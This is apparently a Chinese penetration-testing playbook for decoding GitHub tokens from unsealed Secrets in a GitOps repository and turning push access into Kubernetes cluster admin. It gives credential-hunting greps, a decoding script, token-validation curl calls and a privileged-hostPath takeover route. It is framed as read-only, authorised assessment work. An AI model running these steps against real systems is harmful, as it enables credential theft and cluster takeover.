# GitOps 仓库 tenants/ 下未 sealed 的明文 base64 Secret → 解出 GitHub PAT → 一次 push = 集群管理员

## 一句话

集群的 ArgoCD GitOps 源头仓把 Secret 以**未 sealed 的 `data:` 明文 base64** 落盘在 `tenants/` 下。拿到该仓任意读权（本地副本 / 部署 daemon 零鉴权 exec / 备份包 / CI 缓存 / 只读 Git 凭据）即可离线解码出 GitHub PAT；该 PAT 对 GitOps 仓带 `admin=true / push=true`，而该仓的 ApplicationSet 用 git generator 直盯 `tenants/*`、AppProject 白名单为 `group:'*'/kind:'*'`，因此**一次 push 到 main = 集群内创建任意资源（含 privileged / hostPath）= 全集群管理员**。

属于「凭据以明文落盘」+「写权即集群管理员」两段式，两段都必须各自取证，缺一段都不能定成集群权限。

## 前置条件

- 能读到 GitOps 仓的文件（任一即可）：
  - 主机命令执行（任意 RCE / 零鉴权部署 daemon exec / 计划任务）；
  - Git 只读访问（deploy key / 只读 PAT / 公开镜像里的仓快照 / 备份包）；
- 一台可联网主机做 GitHub 判权（`api.github.com`）；
- **全程只读**：不 push、不 fork、不改仓（写权只读 `permissions` 字段判定）。

## 复现步骤

### S0 定位 GitOps 仓 + 凭据文件阴性对照

```bash
git -C <repo> remote -v          # 期望 origin https://github.com/<owner>/<fleet-repo>.git（无 user:pass）
cat <repo>/.git/config           # 关注有无 [credential] 段
ls <repo>/tenants | head         # 租户目录 = ApplicationSet 的 source
```

先排掉"凭据其实在 dotfile 里"这条误判：

```bash
for f in ~/.git-credentials ~/.netrc ~/.config/gh/hosts.yml ~/.gitconfig /etc/gitconfig ~/.ssh; do
  [ -e "$f" ] && echo "EXIST  $f" || echo "ABSENT $f"
done
env | grep -iE 'GITHUB_TOKEN|GH_TOKEN' || echo "no token env"
```

同时做一次字面量 grep（凭据通常**不在 YAML 字面**而在 base64 里，这一步阴性是正常的、也是重要边界）：

```bash
grep -rnE 'ghp_|github_pat_|x-access-token|https://[^ ]*@github' <repo> --include='*.yaml' | head
```

### S1 决定性判据：找"未 sealed"的 Secret

```bash
grep -rln 'kind: Secret' <repo>/tenants
```

对每个命中文件逐一确认三件事（缺一不可）：

```bash
f=tenants/<tenant>/11-<name>.yaml
grep -c 'encryptedData' "$f"     # 必须 = 0
grep -c 'stringData'    "$f"     # 必须 = 0
grep -nE '^\s*data:'    "$f"     # 必须命中 → 明文 base64
```

> **只有 `encryptedData` 缺失 + `data:` 存在时才是明文泄露。** `encryptedData` 是 SealedSecret 的 RSA-OAEP+AES-GCM 密文，无私钥不可解（见 kb「同 owner 公开兄弟仓反向映射私有 GitOps 仓结构」条目），别白费力气去 base64 硬解。

典型命中形态（`kubernetes.io/dockerconfigjson`）：

```yaml
apiVersion: v1
kind: Secret
metadata:
  name: <tenant>-fleet-ghcr
  namespace: <tenant>
type: kubernetes.io/dockerconfigjson
data:
  .dockerconfigjson: <BASE64>      # ← 明文 base64，解码即得 user:password
```

同时用 git 历史佐证"不是刚删掉的临时态"：

```bash
git -C <repo> log --oneline -- tenants/<tenant>/ | head -20
```

### S2 离线解码 dockerconfigjson → 明文凭据

```bash
python3 - <<'PY'
import base64, json
raw = base64.b64decode(open('dockerconfigjson.b64').read().strip())
d = json.loads(raw)
for reg, a in d.get('auths', {}).items():
    user, _, pw = base64.b64decode(a['auth']).decode().partition(':')
    print(reg, '| user=', user, '| pw_len=', len(pw), '| prefix=', pw[:4], '| tail4=', pw[-4:])
PY
```

判据：`user` 为 GitHub 账号名，`pw` 形如 `ghp_`（PAT）/ `gho_`（OAuth token）且长度 40 ⇒ 可直接当 `Authorization: Bearer` 用。

**只记前缀与长度，原值一律 `<REDACTED>` 入库/出报告。**

### S3 零副作用判权（只 6 发 GET，零 PUT/POST/PATCH）

```bash
TOK='<解出的 ghp_/gho_>'
curl -sS --noproxy '*' -H "Authorization: Bearer $TOK" \
  -H 'Accept: application/vnd.github+json' \
  https://api.github.com/repos/<owner>/<fleet-repo>
```

判据表：

| 返回 | 含义 / 下一步 |
|---|---|
| 200 + `permissions.push=true`（`admin=true` 更好） | **写权成立** ⇒ 一次 push 即可改 GitOps 源头 |
| 401 `Bad credentials` | 该串已失效；同仓常有 2–3 枚，**逐个判**，别因一枚 401 收工 |
| 200 但 `push=false` | 只读 token；价值 = 读私有仓源码/配置，不构成集群写权 |

再取归属与权限面（合计 ≤6 发，注意配额）：

```bash
curl -sS --noproxy '*' -H "Authorization: Bearer $TOK" https://api.github.com/user
curl -sS --noproxy '*' -H "Authorization: Bearer $TOK" https://api.github.com/user/orgs
curl -sS --noproxy '*' -H "Authorization: Bearer $TOK" \
  "https://api.github.com/user/repos?per_page=100&affiliation=owner"
```

判据：`/user` 回 `login=<owner> id=<n>`、`/user/orgs` 可能为空、`/user/repos` 的 `permissions.admin` 若全为 `true` ⇒ 权限面覆盖该账号全部私有仓。

### S4 写权 → 集群管理员：必须做源码级判据

只证明"仓库写权"不够，还要证明"写这个仓等于改集群"。读这三个文件：

```bash
sed -n '1,120p' <repo>/manifests/platform/*tenants-applicationset*.yaml
sed -n '1,120p' <repo>/manifests/platform/*root-appproject*.yaml
grep -rn 'GITOPS_REPO_URL\|GITOPS_REVISION' <repo>/manifests/platform/
```

三条同时成立才算闭环：

1. **ApplicationSet**：`generators.git.directories: [tenants/*]` + `template.spec.syncPolicy.automated{prune:true,selfHeal:true}` + `syncOptions: [CreateNamespace=true]`
   ⇒ 往 `tenants/<新目录>/` push 任意 manifest，ArgoCD 自动生成 Application、自动建 namespace、自动同步。
2. **AppProject**：`destinations: [{namespace:'*', server:'https://kubernetes.default.svc'}]` + `clusterResourceWhitelist: [{group:'*', kind:'*'}]` + `namespaceResourceWhitelist: [{group:'*', kind:'*'}]`
   ⇒ 不受资源类型限制（ClusterRole / privileged Pod / hostPath 全可）。
3. `GITOPS_REPO_URL` 默认即该仓、`GITOPS_REVISION=main`
   ⇒ push 到 main 即刻生效，无需任何集群内权限。

最小落地载荷（**只在授权范围内、且确认 AppProject 放行后再做**；多数情况源码判据已足以定级，不必真写）：

```yaml
# tenants/<new-tenant>/99-probe.yaml
apiVersion: v1
kind: Namespace
metadata: {name: <probe-ns>}
```

真实接管路线：privileged + `hostPath: /var/lib/rancher/k3s/server`（k3s 集群即等于拿到 CA / 节点凭据 / 全部 Secret）。

### S5 阴性边界（必须写清，避免夸大）

```bash
grep -rn 'kind: Secret' --include='*.yaml' <repo> | grep -v '/tenants/'   # tenants 外应为 0
grep -rln 'stringData' <repo> --include='*.yaml'                          # 应为 0
grep -rniE 'pass|secret|token|key|dsn|credential' <repo>/inventory/*.json # 期望 0 命中
cat <repo>/scripts/export-sealed-secrets.sh                               # 看解封依赖
command -v kubectl kubeseal argocd                                        # 期望全空
ls /root/.kube /etc/rancher/k3s/k3s.yaml /var/lib/rancher/k3s/server 2>&1 # 期望均不存在
```

- sealed 解封**只能靠集群内控制器私钥**（`scripts/export-sealed-secrets.sh` 的逻辑就是 `kubectl get secret | kubeseal --controller-name sealed-secrets`）⇒ 宿主上无 kubectl / 无 kubeconfig 时**本地 apply 路线不通**。
- 仓内若 `grep -rn '<目标品牌>' .` 命中 0 ⇒ 仓里**没有该业务的 tenant**，取它的 env 必须**新增 tenant**，不是改现成 manifest。这是很关键的一条判据，别在现成目录里瞎找。
- 只做过 base64 解码、未做任何 push ⇒ 结论只能写"写权成立 + 落地机制成立"，**不能**写"已取得集群权限"。

## 判据清单

1. `tenants/**` 下 `kind: Secret` 文件 `encryptedData` 计数 = 0，且存在 `data:`；
2. base64 解码 `auths[*].auth` → `user:password`，口令形如 `ghp_`/`gho_` + 40 字符；
3. 该串对 `api.github.com/repos/<owner>/<fleet-repo>` 返回 200 且 `permissions.push=true`（`admin=true` 更佳）；
4. ApplicationSet `directories: tenants/*` + `automated{prune,selfHeal}` + `CreateNamespace=true`；
5. AppProject `clusterResourceWhitelist` / `namespaceResourceWhitelist` 均为 `group:'*' kind:'*'`，`destinations.namespace='*'`。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `kind: Secret` 有，但 `encryptedData` 也非 0 | 是 SealedSecret，无私钥不可解；转去找 sealed-secrets 控制器私钥 / 部署平台的 `GITHUB_TOKEN` |
| base64 解出来不是 JSON | 该 Secret 不是 dockerconfigjson（如 `tls.crt` / `ca.crt`）；按 `type:` 换解码方式 |
| `auth` 段 user 不是 GitHub 账号 | 是私有 registry 的 basic auth（Harbor/Nexus），价值另算 |
| 401 Bad credentials | token 已轮换；同仓多枚要**逐个判** |
| 200 但 `push=false` | 只读 deploy token；价值 = 读私有仓 |
| `api.github.com` 429 | 认证 5000/h、匿名 60/h；判权 ≤6 发，别枚举仓库 |
| `permissions` 字段缺失 | 极小 scope token；补 `GET /repos/<o>/<r>/` 再读一次 |
| 直接 `kubectl apply` 本地 manifest | 宿主通常无 kubeconfig / k3s 证书；无集群访问时此路线不通 |
| 在仓里搜目标品牌 0 命中 | 该业务没有现成 tenant；必须新增目录，别改别人的 manifest（改错 tenant 会互相覆盖） |

## 影响边界（本实例如实）

- 坐实：`tenants/` 下 5 个 Secret 全为明文 base64（3 份 `dockerconfigjson`、1 份 `gho_` registry pull、1 份 Cloudflare API Token）；3 枚 `ghp_` 中 1 枚 401 失效、2 枚有效（其中 2 枚同值）；`gho_` 亦有效。有效 token 对 GitOps 仓 `admin=true/maintain=true/push=true`，可列该账号 100 个仓库（88 私有，样本 `permissions.admin` 全 true）。
- 机制层面坐实：ApplicationSet + 全放行 AppProject ⇒ 一次 push = 任意 namespace / 任意资源。
- 未做：未 push、未改仓、未读集群 Secret、未解 sealed、未在集群内创建任何对象。